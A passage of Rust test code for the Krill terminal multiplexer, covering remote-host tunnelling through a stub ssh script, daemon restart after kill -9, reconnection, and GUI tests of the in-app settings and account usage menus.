    use krill_proto::control::{Create, Program};
    use krill_proto::daemon::{Paths, client_hello, handshake};
    use krill_proto::input::Now;
    use krill_proto::ipc::{self, ClientRole};

    struct DaemonGuard {
        local_holder: Child,
        remote_holder: Child,
        base_dir: PathBuf,
    }
    impl Drop for DaemonGuard {
        fn drop(&mut self) {
            use krill_proto::control::{Reply, Request};
            use krill_proto::screen::Msg as _;
            use std::io::Write as _;

            // holder 종료만으로는 krilld·PTY가 죽지 않는 것이 제품의 생존 보장이다.
            // 테스트가 만든 세션을 먼저 닫고 현재 세대의 데몬 PID를 수집해 명시적으로 정리한다.
            let mut daemons = Vec::new();
            for host in ["l", "r"] {
                let socket = self.base_dir.join(host).join("run/krilld.sock");
                if let Ok(mut c) = handshake(
                    &socket,
                    &client_hello(ClientRole::Cli, "mk131-cleanup"),
                    Duration::from_secs(2),
                ) {
                    daemons.push(c.server.instance_id);
                    if c.stream.write_all(&Request::List.encode().unwrap()).is_ok()
                        && let Ok(Some((kind, body))) = ipc::read_frame(&mut c.stream)
                        && let Ok(Reply::Sessions(sessions)) = Reply::decode(kind, &body)
                    {
                        for info in sessions {
                            c.stream
                                .write_all(
                                    &Request::Close {
                                        session: info.session,
                                    }
                                    .encode()
                                    .unwrap(),
                                )
                                .ok();
                            ipc::read_frame(&mut c.stream).ok();
                        }
                    }
                }
            }
            thread::sleep(Duration::from_millis(150));
            self.local_holder.kill().ok();
            self.local_holder.wait().ok();
            self.remote_holder.kill().ok();
            self.remote_holder.wait().ok();
            for pid in daemons {
                Command::new("/bin/kill")
                    .args(["-9", &pid.to_string()])
                    .status()
                    .ok();
            }
            fs::remove_dir_all(&self.base_dir).ok();
        }
    }

    let wait = Duration::from_secs(15);
    let exe = std::env::current_exe().unwrap();
    let bin_dir = exe
        .parent()
        .and_then(Path::parent)
        .expect("target/debug directory");
    let mk_bin = bin_dir.join("krill");
    let holder_bin = bin_dir.join("krill-holder");
    let krilld_bin = bin_dir.join("krilld");
    if !mk_bin.exists() || !holder_bin.exists() || !krilld_bin.exists() {
        let status = Command::new(env!("CARGO"))
            .args([
                "build",
                "--locked",
                "--bins",
                "-p",
                "krill",
                "-p",
                "krill-holder",
                "-p",
                "krilld",
            ])
            .status()
            .unwrap();
        assert!(status.success(), "building helper binaries failed");
    }

    // macOS UDS 104바이트 제한 안에 들도록 짧은 임시 경로를 쓴다.
    let base_dir = std::env::temp_dir().join(format!("m131-{}", std::process::id()));
    fs::remove_dir_all(&base_dir).ok();
    let local_dir = base_dir.join("l");
    let remote_dir = base_dir.join("r");
    let tunnel_dir = base_dir.join("t");
    fs::create_dir_all(&local_dir).unwrap();
    fs::create_dir_all(&remote_dir).unwrap();
    fs::create_dir_all(&tunnel_dir).unwrap();

    let local_sock = local_dir.join("run/krilld.sock");
    let remote_sock = remote_dir.join("run/krilld.sock");

    let spawn_holder = |state: &Path, sock: &Path| -> Child {
        Command::new(&holder_bin)
            .arg(&krilld_bin)
            .arg(sock)
            .env("KRILL_STATE_DIR", state)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap()
    };

    let local_holder = spawn_holder(&local_dir, &local_sock);
    let remote_holder = spawn_holder(&remote_dir, &remote_sock);
    let _guard = DaemonGuard {
        local_holder,
        remote_holder,
        base_dir: base_dir.clone(),
    };

    let wait_daemon = |sock: &Path, label: &str| -> u32 {
        let deadline = Instant::now() + wait;
        loop {
            if let Ok(c) = handshake(sock, &client_hello(ClientRole::App, label), wait) {
                return u32::try_from(c.server.instance_id).unwrap();
            }
            assert!(
                Instant::now() < deadline,
                "{label} daemon startup timed out"
            );
            thread::sleep(Duration::from_millis(20));
        }
    };

    let local_pid = wait_daemon(&local_sock, "mk131-local");
    let remote_pid_1 = wait_daemon(&remote_sock, "mk131-remote");
    assert_ne!(local_pid, remote_pid_1);

    // 가짜 ssh 포워더: `-L <local>:<remote>` 인자를 받아 `krill __forward`로 원격 krilld 소켓에 프록시한다.
    let fake_ssh = base_dir.join("fake-ssh.sh");
    let ssh_log = base_dir.join("ssh-argv");
    let ssh_errors = base_dir.join("ssh-stderr");
    fs::write(
        &fake_ssh,
        format!(
            "#!/bin/sh\n\
             printf '%s\\n' \"$@\" >> '{}'\n\
             fwd=\"\"\n\
             prev=\"\"\n\
             for a in \"$@\"; do\n\
               if [ \"$prev\" = \"-L\" ]; then fwd=\"$a\"; fi\n\
               prev=\"$a\"\n\
             done\n\
             local_s=\"${{fwd%%:*}}\"\n\
             remote_s=\"${{fwd#*:}}\"\n\
             if [ -z \"$fwd\" ] || [ \"$local_s\" = \"$fwd\" ]; then exit 2; fi\n\
             exec '{}' __forward \"$local_s\" \"$remote_s\" 2>> '{}'\n",
            ssh_log.display(),
            mk_bin.display(),
            ssh_errors.display()
        ),
    )
    .unwrap();
    fs::set_permissions(&fake_ssh, fs::Permissions::from_mode(0o755)).unwrap();

    let local_paths = Paths {
        socket: local_sock.clone(),
        holder: holder_bin.clone(),
        krilld: krilld_bin.clone(),
    };
    let local_target = HostTarget::local(local_paths.clone());
    assert!(local_target.allow_local_launch());

    let manager = HostManager::with_ssh_program(tunnel_dir.clone(), fake_ssh.into_os_string());
    let remote_spec = RemoteHostSpec {
        id: "studio".into(),
        label: "Mac Studio".into(),
        address: "owen@studio.local".into(),
        port: Some(2222),
        identity_file: Some("/tmp/key with spaces".into()),
        remote_socket: Some(remote_sock.to_string_lossy().into_owned()),
    };
    manager.sync_specs(std::slice::from_ref(&remote_spec));
    let remote_host_id = HostId::Remote("studio".into());
    let remote_target = manager
        .target_for(&remote_host_id, Some(&local_paths))
        .unwrap();
    assert!(!remote_target.allow_local_launch());

    // 1. 내 Mac과 원격 호스트 각각에 셸 세션을 띄운다.
    let sh_create = |cwd: &Path| Create {
        account: None,
        program: Program::Custom {
            program: b"/usr/bin/env".to_vec(),
            args: vec![
                b"HISTFILE=/dev/null".to_vec(),
                b"PS1=$ ".to_vec(),
                b"/bin/sh".to_vec(),
            ],
        },
        cwd: cwd.as_os_str().as_bytes().to_vec(),
        cols: 80,
        rows: 24,
    };
    let pane::Found::Live(local_sid, true) =
        pane::ensure_session_in(&local_target, None, &sh_create(&local_dir)).unwrap()
    else {
        panic!("expected new local session");
    };
    let pane::Found::Live(remote_sid, true) =
        pane::ensure_session_in(&remote_target, None, &sh_create(&remote_dir)).unwrap_or_else(
            |err| {
                panic!(
                    "remote session failed: {err}; argv: {:?}; stderr: {:?}",
                    fs::read_to_string(&ssh_log),
                    fs::read_to_string(&ssh_errors)
                );
            },
        )
    else {
        panic!("expected new remote session");
    };
    assert_eq!(manager.status("studio"), HostStatus::Connected);
    assert_eq!(manager.tunnel_starts("studio"), 1);
    let argv = fs::read_to_string(&ssh_log).unwrap();
    assert!(
        argv.contains("-p\n2222\n-i\n/tmp/key with spaces\n"),
        "{argv}"
    );
    // 터널은 -N 대신 -T + 원격 `cat >/dev/null`(부모 kill -9 시 ssh 종료, linux-host 0282c391 B1).
    assert!(argv.contains("-T\n-L\n"), "{argv}");
    assert!(argv.ends_with("cat >/dev/null\n"), "{argv}");
    assert!(argv.contains("ServerAliveInterval=15\n"), "{argv}");
    assert!(
        !argv.contains("$HOME"),
        "explicit socket must skip HOME query: {argv}"
    );

    // 2. 두 호스트의 `sidebar::status_source` 스냅샷이 각각 세션을 가져오고,
    //    영속 터널 재사용으로 `tunnel_starts`는 여전히 1이어야 한다.
    let local_source = sidebar::status_source(local_target.clone());
    let remote_source = sidebar::status_source(remote_target.clone());
    let local_snap = local_source.fetch().unwrap();
    let remote_snap = remote_source.fetch().unwrap();
    assert!(local_snap.sessions.iter().any(|s| s.id == local_sid));
    assert!(remote_snap.sessions.iter().any(|s| s.id == remote_sid));
    assert_eq!(
        manager.tunnel_starts("studio"),
        1,
        "sidebar polling and session creation must share a single persistent tunnel"
    );

    // 3. 내 Mac 패인과 원격 패인에 붙어 각각 명령을 보내고 출력을 확인한다.
    let attach_live = |target: &HostTarget,
                       sid: krill_proto::SessionId,
                       pane_model: &mut Pane<pane::Writer>|
     -> mpsc::Receiver<(u8, Vec<u8>)> {
        let known = pane_model.known(sid);
        let linked = pane::attach(target, sid, known).unwrap();
        let _ = pane_model.link(
            sid,
            linked.instance,
            linked.writer,
            linked.features,
            Now::get(),
        );
        let (tx, rx) = mpsc::channel();
        let mut reader = linked.reader;
        thread::spawn(move || {
            while let Ok(Some(f)) = ipc::read_frame(&mut reader) {
                if tx.send(f).is_err() {
                    break;
                }
            }
        });
        rx
    };

    let screen_contains = |pane_model: &Pane<pane::Writer>, needle: &str| -> bool {
        pane_model.shown().rows.iter().any(|r| {
            let line: String = r.iter().map(|c| c.ch).collect();
            line.contains(needle)
        })
    };

    let wait_until =
        |pane_model: &mut Pane<pane::Writer>, rx: &mpsc::Receiver<(u8, Vec<u8>)>, needle: &str| {
            let deadline = Instant::now() + wait;
            while !screen_contains(pane_model, needle) {
                let rem = deadline.saturating_duration_since(Instant::now());
                assert!(!rem.is_zero(), "timed out waiting for {needle:?}");
                let (k, b) = rx.recv_timeout(rem).expect("stream closed before needle");
                pane_model.frame(k, &b).unwrap();
            }
        };

    let mut local_pane = Pane::default();
    let local_rx = attach_live(&local_target, local_sid, &mut local_pane);
    let mut remote_pane = Pane::default();
    let remote_rx = attach_live(&remote_target, remote_sid, &mut remote_pane);

    assert_eq!(
        local_pane.input(b"printf '%s%s\\n' LOCAL_ BEFORE_KILL\n", Now::get()),
        None
    );
    assert_eq!(
        remote_pane.input(
            b"survived=REMOTE; printf '%s%s\\n' \"$survived\" _BEFORE_KILL\n",
            Now::get()
        ),
        None
    );
    wait_until(&mut local_pane, &local_rx, "LOCAL_BEFORE_KILL");
    wait_until(&mut remote_pane, &remote_rx, "REMOTE_BEFORE_KILL");

    // 4. 원격 `krilld`를 `kill -9` 한다.
    assert!(
        Command::new("/bin/kill")
            .args(["-9", &remote_pid_1.to_string()])
            .status()
            .unwrap()
            .success()
    );

    // 5. 원격 `krilld`가 죽은 직후에도 내 Mac 세션은 전혀 영향받지 않고 즉시 응답한다.
    assert_eq!(
        local_pane.input(
            b"printf '%s%s\\n' LOCAL_ UNAFFECTED_BY_REMOTE_KILL\n",
            Now::get()
        ),
        None
    );
    wait_until(
        &mut local_pane,
        &local_rx,
        "LOCAL_UNAFFECTED_BY_REMOTE_KILL",
    );

    // 6. 원격 `krill-holder`가 원격 `krilld`를 재기동하면, 영속 터널(`remote_target`)을 통해
    //    원격 패인이 자동 재연결·재동기화(`Known`)되어 이전 출력(`REMOTE_BEFORE_KILL`)을 유지하고
    //    새 입력(`REMOTE_AFTER_RECONNECT`)도 정상 반영된다.
    let deadline = Instant::now() + wait;
    let remote_pid_2 = loop {
        if let Ok(c) = remote_target.connect(&client_hello(ClientRole::App, "mk131-reconnected")) {
            let pid = u32::try_from(c.server.instance_id).unwrap();
            if pid != remote_pid_1 {
                break pid;
            }
        }
        assert!(
            Instant::now() < deadline,
            "remote krilld did not restart behind holder"
        );
        thread::sleep(Duration::from_millis(30));
    };
    assert_ne!(remote_pid_1, remote_pid_2);

    let _ = remote_pane.unlink();
    let remote_rx = attach_live(&remote_target, remote_sid, &mut remote_pane);
    assert_eq!(
        remote_pane.input(
            b"printf '%s%s\\n' \"$survived\" _AFTER_RECONNECT\n",
            Now::get()
        ),
        None
    );
    wait_until(&mut remote_pane, &remote_rx, "REMOTE_AFTER_RECONNECT");
    assert!(
        screen_contains(&remote_pane, "REMOTE_BEFORE_KILL"),
        "resynced remote pane must preserve screen content from before remote krilld kill -9"
    );
    assert_eq!(
        manager.tunnel_starts("studio"),
        1,
        "remote krilld restart behind live forwarder must reuse the existing tunnel"
    );

    // 7. 터널이 강제 종료된 뒤(`kill_tunnel`) 재연결 시 지수 백오프 후 새 터널을 띄워 다시 붙는다.
    manager.kill_tunnel("studio");
    assert_eq!(manager.status("studio"), HostStatus::Disconnected);
    thread::sleep(HostManager::backoff_delay(1) + Duration::from_millis(20));
    let remote_target_2 = manager
        .target_for(&remote_host_id, Some(&local_paths))
        .unwrap();
    let snap_after = sidebar::status_source(remote_target_2).fetch().unwrap();
    assert!(snap_after.sessions.iter().any(|s| s.id == remote_sid));
    assert_eq!(manager.status("studio"), HostStatus::Connected);
    assert_eq!(manager.tunnel_starts("studio"), 2);
}

#[gpui::test]
fn settings_view_switches_in_app_without_second_window_and_preserves_sessions(
    cx: &mut TestAppContext,
) {
    use krill_proto::input::Input;
    use krill_proto::screen::Msg as _;

    let layout = state_path("in-app-settings");
    let state_dir = layout.parent().unwrap().to_path_buf();
    let (view, cx) = open(cx, layout);
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs.set_nonblocking(true).unwrap();

    cx.update(|_, cx| {
        krill_app_core::settings::init_at(Some(state_dir), cx);
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, krill_proto::SessionId(51));
            s.attach_test(pane, krill_proto::SessionId(51), ours, cx);
        });
    });
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1);
    assert!(cx.debug_bounds("admin-center").is_none());
    assert!(cx.debug_bounds("titlebar").is_some());

    // 1. Clicking sidebar settings button opens Admin Center in-place in the same window.
    let btn = cx
        .debug_bounds("sidebar-settings")
        .expect("sidebar-settings button");
    cx.simulate_click(btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1, "must not open a second OS window");
    assert!(cx.debug_bounds("admin-modal").is_some());
    assert!(cx.debug_bounds("admin-center").is_some());
    assert!(
        cx.debug_bounds("titlebar").is_some(),
        "workspace tab bar stays visible behind the centered Settings modal"
    );
    assert!(
        cx.debug_bounds("status-bar-left").is_some(),
        "status bar stays anchored at the bottom"
    );
    assert!(cx.update(|_, cx| view.read(cx).live.contains_key(&pane)));

    // 2. Terminal edit shortcuts (Cmd-K clear, Cmd-V paste, Cmd-D split)
    //    must not leak to the hidden PTY or mutate hidden terminal panes while Settings is open.
    //    OWE-860: Cmd-W (ClosePane) closes Settings instead, still without touching panes.
    cx.update(|_, cx| {
        cx.write_to_clipboard(ClipboardItem::new_string("leaked-clipboard".into()));
    });
    cx.simulate_keystrokes("cmd-k cmd-v cmd-d");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert_eq!(layout_of(&view, cx).visible().len(), 1);
    assert!(
        cx.debug_bounds("admin-center").is_some(),
        "Settings view remains open and hidden terminal pane is untouched"
    );
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_none(),
        "OWE-860: Cmd-W closes Settings"
    );
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert_eq!(
        layout_of(&view, cx).visible().len(),
        1,
        "closing Settings via Cmd-W must not close the pane"
    );

    // Settings를 다시 열어 Cmd-F 검색 경로를 검증한다.
    let btn = cx
        .debug_bounds("sidebar-settings")
        .expect("sidebar-settings button");
    cx.simulate_click(btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_some());

    // Cmd-F inside in-app Settings focuses search input; typing does not leak to the PTY.
    cx.simulate_keystrokes("cmd-f t h e m e");
    cx.run_until_parked();
    assert!(
        matches!(
            krill_proto::ipc::read_frame(&mut theirs),
            Err(e) if e.kind() == std::io::ErrorKind::WouldBlock
        ),
        "keystrokes in Settings must never leak to the terminal PTY"
    );

    // 3. First Escape clears the non-empty search query while staying in Settings;
    //    second Escape closes Settings and restores workspace focus.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_some(),
        "first Escape only clears non-empty search query"
    );
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_none(),
        "second Escape returns to workspace"
    );
    assert!(cx.debug_bounds("titlebar").is_some());

    // 4. open_window_at_tab(AdminTab::Accounts) switches to in-app Settings on the Accounts tab,
    //    and clicking the modal close button returns to the workspace with the live terminal intact.
    cx.update(|_, cx| {
        krill_app_core::settings::open_window_at_tab(
            krill_app_core::settings::AdminTab::Accounts,
            cx,
        );
    });
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1);
    assert!(cx.debug_bounds("admin-center").is_some());
    assert!(cx.debug_bounds("admin-accounts-refresh").is_some());
    assert!(cx.debug_bounds("admin-auto-switch-strip").is_none());

    let back = cx
        .debug_bounds("admin-modal-close")
        .expect("admin-modal-close button");
    cx.simulate_click(back.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_none());
    assert!(cx.debug_bounds("titlebar").is_some());
    assert!(cx.update(|_, cx| view.read(cx).live.contains_key(&pane)));

    // 5. After returning from Settings, typing in the workspace reaches the live PTY again.
    cx.simulate_keystrokes("x");
    cx.run_until_parked();
    let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
    assert_eq!(Input::decode(k, &b).unwrap().bytes, b"x");
}

/// OWE-855: 인앱 설정이 메인 창 제목을 "설정"으로 덮은 뒤 복귀·워크트리 전환 시에도
/// 복원되지 않는다. 메인 창은 설정 열림 시 설정 제목, 닫힘 시 "Krill"로 복원한다.
#[gpui::test]
fn owe855_main_window_title_restored_after_settings(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("owe855-window-title"));
    cx.run_until_parked();
    assert_eq!(
        cx.window_title().as_deref(),
        Some(krill_app_core::i18n::catalog::shell::APP_TITLE.get())
    );
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.open_settings(
                krill_app_core::settings::AdminTab::Appearance,
                Some(window),
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(
        cx.window_title().as_deref(),
        Some(krill_app_core::i18n::catalog::settings::TITLE.get())
    );
    cx.update(|window, cx| view.update(cx, |s, cx| s.close_settings(Some(window), cx)));
    cx.run_until_parked();
    assert_eq!(
        cx.window_title().as_deref(),
        Some(krill_app_core::i18n::catalog::shell::APP_TITLE.get())
    );
    // 워크트리 전환相当: 다시 렌더해도 제목이 유지된다.
    cx.update(|_, cx| view.update(cx, |_, cx| cx.notify()));
    cx.run_until_parked();
    assert_eq!(
        cx.window_title().as_deref(),
        Some(krill_app_core::i18n::catalog::shell::APP_TITLE.get())
    );
}

/// OWE-860: ⌘,는 설정 토글이다. 열린 상태에서 누르면 닫히고, 탐색 단축키(⌘J·⌘B)는
/// 설정을 먼저 닫고 동작한다. Shell 키 문맥이 설정 화면에서도 유지되기 때문이다.
#[gpui::test]
fn settings_comma_toggles_in_app_and_nav_keys_close_first(cx: &mut TestAppContext) {
    let layout = state_path("owe-860-toggle");
    let (view, cx) = open(cx, layout);
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-,");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_some(),
        "cmd-, opens settings from the workspace"
    );
    assert_eq!(cx.windows().len(), 1, "settings stays in the main window");
    cx.simulate_keystrokes("cmd-,");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_none(),
        "cmd-, closes settings and returns to the workspace"
    );
    let btn = cx
        .debug_bounds("sidebar-settings")
        .expect("sidebar-settings button");
    cx.simulate_click(btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_some());
    // ⌘J는 설정을 닫고 Jump 팔레트를 연다.
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_none(),
        "cmd-j closes settings first"
    );
    assert!(
        cx.update(|_, cx| view.read(cx).jump.is_some()),
        "jump palette opens"
    );
    // Jump를 닫고 설정을 다시 열어 ⌘B를 확인한다.
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    let btn = cx
        .debug_bounds("sidebar-settings")
        .expect("sidebar-settings button");
    cx.simulate_click(btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_some());
    assert!(!cx.update(|_, cx| view.read(cx).sidebar_collapsed));
    cx.simulate_keystrokes("cmd-b");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("admin-center").is_none(),
        "cmd-b closes settings first"
    );
    assert!(cx.update(|_, cx| view.read(cx).sidebar_collapsed));
}

#[gpui::test]
fn status_provider_usage_menu_renders_comparison_columns_and_opens_in_app_accounts_tab(
    cx: &mut TestAppContext,
) {
    use krill_proto::usage::{
        AccountInfo, AccountsSnapshot, AutoSwitchPolicy, ProviderKind, Snapshot, Window,
    };

    let layout = state_path("provider-usage-menu");
    let state_dir = layout.parent().unwrap().to_path_buf();
    let (view, cx) = open(cx, layout);
    cx.update(|_, cx| {
        krill_app_core::settings::init_at(Some(state_dir), cx);
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.accounts_snapshot = (AccountsSnapshot {
                accounts: vec![
                    AccountInfo {
                        id: "claude-orca-cache-only".into(),
                        provider: ProviderKind::Claude,
                        label: "Orca cache only".into(),
                        email: None,
                        profile_dir: String::new(),
                        active: false,
                        host_default: false,
                        stale: false,
                        usage: Snapshot::default(),
                    },
                    AccountInfo {
                        id: "work".into(),
                        provider: ProviderKind::Claude,
                        label: "Work Max".into(),
                        email: Some("owen@work.dev".into()),
                        profile_dir: "/tmp/claude-work".into(),
                        active: false,
                        host_default: false,
                        stale: false,
                        usage: Snapshot {
                            five_hour: Some(Window {
                                percent: 12,
                                resets_at: Some("3h 10m".into()),
                            }),
                            seven_day: Some(Window {
                                percent: 25,
                                resets_at: Some("4d 2h".into()),
                            }),
                        },
                    },
                    AccountInfo {
                        id: "host_default".into(),
                        provider: ProviderKind::Claude,
                        label: "시스템 기본값 (~/.claude)".into(),
                        email: Some("alice@example.dev".into()),
                        profile_dir: "/Users/alice/.claude".into(),
                        active: true,
                        host_default: true,
                        stale: false,
                        usage: Snapshot {
                            five_hour: Some(Window {
                                percent: 64,
                                resets_at: Some("1h 45m".into()),
                            }),
                            seven_day: Some(Window {
                                percent: 41,
                                resets_at: Some("5d 8h".into()),
                            }),
                        },
                    },
                ],
                auto_switch: AutoSwitchPolicy::default(),
                switched: Vec::new(),
                // OWE-703 1단계: 상태 꼬리는 데몬 스냅샷에만 있다(테스트 픽스처는 모름).
                statuses: Vec::new(),
                advanced: krill_proto::usage::AccountPolicyState::default(),
                connections: Box::default(),
                details: Box::default(),
            })
            .into();
            cx.notify();
        });
    });
    cx.simulate_resize(gpui::size(px(1800.), px(900.)));
    cx.run_until_parked();

    let pill = cx
        .debug_bounds("status-provider-pill-claude")
        .expect("Claude provider pill");
    cx.simulate_click(pill.center(), Modifiers::default());
    cx.run_until_parked();

    for selector in [
        "status-provider-table-header",
        "status-provider-account-claude-host_default-5h",
        "status-provider-account-claude-host_default-7d",
        "status-provider-account-claude-host_default",
        "status-provider-account-claude-work",
        "status-provider-open-accounts",
    ] {
        assert!(
            cx.debug_bounds(selector).is_some(),
            "missing provider comparison element: {selector}"
        );
    }

    let bar = cx.debug_bounds("status-bar").unwrap();
    let header = cx.debug_bounds("status-provider-table-header").unwrap();
    let last = cx.debug_bounds("status-provider-open-accounts").unwrap();
    assert!(
        header.top() >= px(0.) && last.bottom() <= bar.top(),
        "provider table must sit above the status bar: {header:?} {last:?} vs {bar:?}"
    );

    // host_default must be sorted above other accounts.
    assert!(
        cx.debug_bounds("status-provider-account-claude-claude-orca-cache-only")
            .is_none(),
        "Orca cache-only accounts must not render in the status menu"
    );
    let host_row = cx
        .debug_bounds("status-provider-account-claude-host_default")
        .unwrap();
    let work_row = cx
        .debug_bounds("status-provider-account-claude-work")
        .unwrap();
    assert!(
        host_row.top() < work_row.top(),
        "host_default account row must appear before secondary accounts: {host_row:?} vs {work_row:?}"
    );

    // Clicking "Open Accounts settings..." closes the popover and switches to the in-app Accounts tab.
    let open_accounts = cx.debug_bounds("status-provider-open-accounts").unwrap();
    cx.simulate_click(open_accounts.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(cx.windows().len(), 1);
    assert!(cx.debug_bounds("admin-center").is_some());
    assert!(cx.debug_bounds("admin-accounts-refresh").is_some());
    assert!(cx.debug_bounds("admin-auto-switch-strip").is_none());
}

/// 상태바 Codex 팝업의 "사용량 초기화" 2단계 확인(무장 → 실행/취소).
#[gpui::test]
fn status_provider_usage_menu_reset_credit_arms_and_confirms(cx: &mut TestAppContext) {
    use krill_proto::usage::{
        AccountInfo, AccountMeters, AccountsSnapshot, ProviderKind, Snapshot, UsageMeter, Window,
    };

    let layout = state_path("provider-usage-reset");
    let state_dir = layout.parent().unwrap().to_path_buf();
    let (view, cx) = open(cx, layout);
    cx.update(|_, cx| {
        krill_app_core::settings::init_at(Some(state_dir), cx);
    });
    cx.run_until_parked();
    let codex = AccountInfo {
        id: "codex-main".into(),
        provider: ProviderKind::Codex,
        label: "Codex Main".into(),
        email: Some("codex@example.dev".into()),
        profile_dir: "/tmp/codex-main".into(),
        active: true,
        host_default: false,
        stale: false,
        usage: Snapshot {
            five_hour: Some(Window {
                percent: 72,
                resets_at: Some("2h 5m".into()),
            }),
            seven_day: Some(Window {
                percent: 31,
                resets_at: Some("5d 1h".into()),
            }),
        },
    };
    let with_credits = |credits: &str| AccountsSnapshot {
        accounts: vec![codex.clone()],
        auto_switch: krill_proto::usage::AutoSwitchPolicy::default(),
        switched: Vec::new(),
        statuses: Vec::new(),
        advanced: krill_proto::usage::AccountPolicyState::default(),
        connections: Box::default(),
        details: Box::new(krill_proto::usage::ProviderDetails {
            supported: true,
            accounts: vec![AccountMeters {
                account_id: codex.id.clone(),
                plan: Some("plus".into()),
                meters: vec![
                    UsageMeter {
                        key: "5h".into(),
                        label: "5h".into(),
                        window: codex.usage.five_hour.clone(),
                        value: None,
                    },
                    UsageMeter {
                        key: "reset_credits".into(),
                        label: "Reset credits".into(),
                        window: None,
                        value: Some(credits.to_owned()),
                    },
                ],
            }],
            handoffs: Vec::new(),
        }),
    };
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.accounts_snapshot = (with_credits("2")).into();
            cx.notify();
        });
    });
    cx.simulate_resize(gpui::size(px(1800.), px(900.)));
    cx.run_until_parked();
    let open_menu = |cx: &mut VisualTestContext| {
        let pill = cx
            .debug_bounds("status-provider-pill-codex")
            .expect("Codex provider pill");
        cx.simulate_click(pill.center(), Modifiers::default());
        cx.run_until_parked();
        // 마지막 설정 행에서 두 칸 위의 전환·초기화 서브메뉴를 연다.
        cx.simulate_keystrokes("up up up right");
        cx.run_until_parked();
    };
    open_menu(cx);
    // 1단계 행을 누르면 무장하고 메뉴가 닫힌다.
    let arm = cx
        .debug_bounds("status-provider-reset-usage")
        .expect("reset arm row");
    cx.simulate_click(arm.center(), Modifiers::default());
    cx.run_until_parked();
    // 다시 열면 안내·실행·취소 행이 보인다.
    open_menu(cx);
    for selector in [
        "status-provider-reset-usage-info",
        "status-provider-reset-usage-confirm",
        "status-provider-reset-usage-cancel",
    ] {
        assert!(
            cx.debug_bounds(selector).is_some(),
            "missing reset confirm row: {selector}"
        );
    }
    assert!(cx.debug_bounds("status-provider-reset-usage").is_none());
    // 취소하면 무장이 풀린다.
    let cancel = cx
        .debug_bounds("status-provider-reset-usage-cancel")
        .unwrap();
    cx.simulate_click(cancel.center(), Modifiers::default());
    cx.run_until_parked();
    open_menu(cx);
    assert!(cx.debug_bounds("status-provider-reset-usage").is_some());
    assert!(
        cx.debug_bounds("status-provider-reset-usage-confirm")
            .is_none()
    );
    // 실행하면 소진 요청을 보내고(테스트에 데몬이 없어 실패 배너) 무장이 풀린다.
    let arm = cx.debug_bounds("status-provider-reset-usage").unwrap();
    cx.simulate_click(arm.center(), Modifiers::default());
    cx.run_until_parked();
    open_menu(cx);
    let confirm = cx
        .debug_bounds("status-provider-reset-usage-confirm")
        .unwrap();
    cx.simulate_click(confirm.center(), Modifiers::default());
    cx.run_until_parked();
    let notice = cx.update(|_, cx| view.read(cx).notice.clone());
    assert!(notice.is_some(), "consume failure must surface a notice");
    // 크레딧이 없으면 비활성 행만 보인다.
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.notice = None;
            shell.accounts_snapshot = (with_credits("0")).into();
            cx.notify();
        });
    });
    cx.run_until_parked();
    open_menu(cx);
    assert!(
        cx.debug_bounds("status-provider-reset-usage").is_some(),
        "exhausted credits still show a disabled row"
    );
    assert!(
        cx.debug_bounds("status-provider-reset-usage-confirm")
            .is_none()
    );
    // 미터가 아직 없으면(초기 로드/로컬 파일 폴백) 가능 여부를 모르므로 누를 수 없다.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            let mut snap = with_credits("1");
            snap.details.accounts.clear();
            shell.accounts_snapshot = snap.into();
            cx.notify();
        });
    });
    cx.run_until_parked();
    open_menu(cx);
    let unprobed = cx
        .debug_bounds("status-provider-reset-usage")
        .expect("unprobed account shows a disabled reset row");
    cx.simulate_click(unprobed.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.update(|_, cx| view.read(cx).reset_armed.is_none()),
        "clicking the unprobed reset row must not arm confirmation"
    );
}

/// 닫기 버튼·가운데 버튼 모두 탭 세션을 데몬에서 끝낸다(Orca처럼 닫기 = 종료).
#[gpui::test]
fn pointer_closed_tabs_end_their_session(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("pointer-reopen"));
    for middle in [false, true] {
        cx.simulate_keystrokes("cmd-t");
        let pane = layout_of(&view, cx).active_tab().focused;
        let session = krill_proto::SessionId(if middle { 702 } else { 701 });
        cx.update(|_, cx| {
            view.update(cx, |s, cx| {
